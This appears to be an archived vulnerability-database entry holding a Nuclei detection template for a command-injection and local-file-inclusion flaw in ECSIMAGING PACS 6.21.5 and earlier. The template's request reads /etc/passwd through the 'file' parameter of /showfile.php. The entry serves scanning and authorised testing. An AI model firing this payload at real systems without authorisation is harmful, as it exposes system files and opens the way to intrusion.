---
title: 'ecsimagingpacs-rce: ECSIMAGING PACS <= 6.21.5 - Command Execution and Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: ''
product: ECSIMAGING PACS
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/ecsimagingpacs-rce.yaml
biupoc_url: https://poc.biu.life/ti/GHOHxrZ4q9EIXHviPnxPNdw-JQLt9vTkvAkSEV0Yyg14hGhnFxUK4F4hfmClps0Ut1rf4qv_jz9We9uOfeSE1Y5azNkT-qgelzyt0k1DMXj7hUF3DY6WVdQECl_pJbuYmVrA4OdfXUDXTogBlcM
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/ecsimagingpacs-rce.yaml
- https://www.cve.org/CVERecord?id=CVE-2021-3029
- https://github.com/projectdiscovery/nuclei-templates/commits?after=a3fbef4bfc2fa27f59b23013b8507a1dc531a9ca+34
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v9.0.1
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/ecsimagingpacs-rce.yaml
---

# ecsimagingpacs-rce: ECSIMAGING PACS <= 6.21.5 - Command Execution and Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/GHOHxrZ4q9EIXHviPnxPNdw-JQLt9vTkvAkSEV0Yyg14hGhnFxUK4F4hfmClps0Ut1rf4qv_jz9We9uOfeSE1Y5azNkT-qgelzyt0k1DMXj7hUF3DY6WVdQECl_pJbuYmVrA4OdfXUDXTogBlcM) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：ECSIMAGING PACS
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

ECSIMAGING PACS Application 6.21.5 and below suffer from a command injection vulnerability and a local file include vulnerability. The 'file' parameter on the page /showfile.php can be exploited to perform command execution or local file inclusion. Often on ECSIMAGING PACS, the www-data user has sudo NOPASSWD access.

## PoC

```yaml
id: ecsimagingpacs-rce

info:
  name: ECSIMAGING PACS <= 6.21.5 - Command Execution and Local File Inclusion
  author: ritikchaddha
  severity: critical
  description: ECSIMAGING PACS Application 6.21.5 and below suffer from a command injection vulnerability and a local file include vulnerability. The 'file' parameter on the page /showfile.php can be exploited to perform command execution or local file inclusion. Often on ECSIMAGING PACS, the www-data user has sudo NOPASSWD access.
  reference:
    - https://www.exploit-db.com/exploits/49388
  classification:
    cwe-id: CWE-78
  metadata:
    verified: false
    max-request: 1
  tags: ecsimagingpacs,rce,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/showfile.php?file=/etc/passwd"

    matchers-condition: and
    matchers:
      - type: regex
        regex:
          - "root:.*:0:0:"

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100a95f77546436363c9a6b46f74bad4a78d6d24bd6dc0cc60be1c1a6690296395b02207e87940f16a66478d4c63d45ae64012dd6c99565911da72e74caf73248ddb9a2:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_ecsimagingpacs-rce-ecsimaging-pacs-6-21-5-command-execution-and-local-file-inclusion.yaml`](../../pocs/2025/2025_ecsimagingpacs-rce-ecsimaging-pacs-6-21-5-command-execution-and-local-file-inclusion.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/ecsimagingpacs-rce.yaml
- https://www.cve.org/CVERecord?id=CVE-2021-3029
- https://github.com/projectdiscovery/nuclei-templates/commits?after=a3fbef4bfc2fa27f59b23013b8507a1dc531a9ca+34
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v9.0.1
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/ecsimagingpacs-rce.yaml
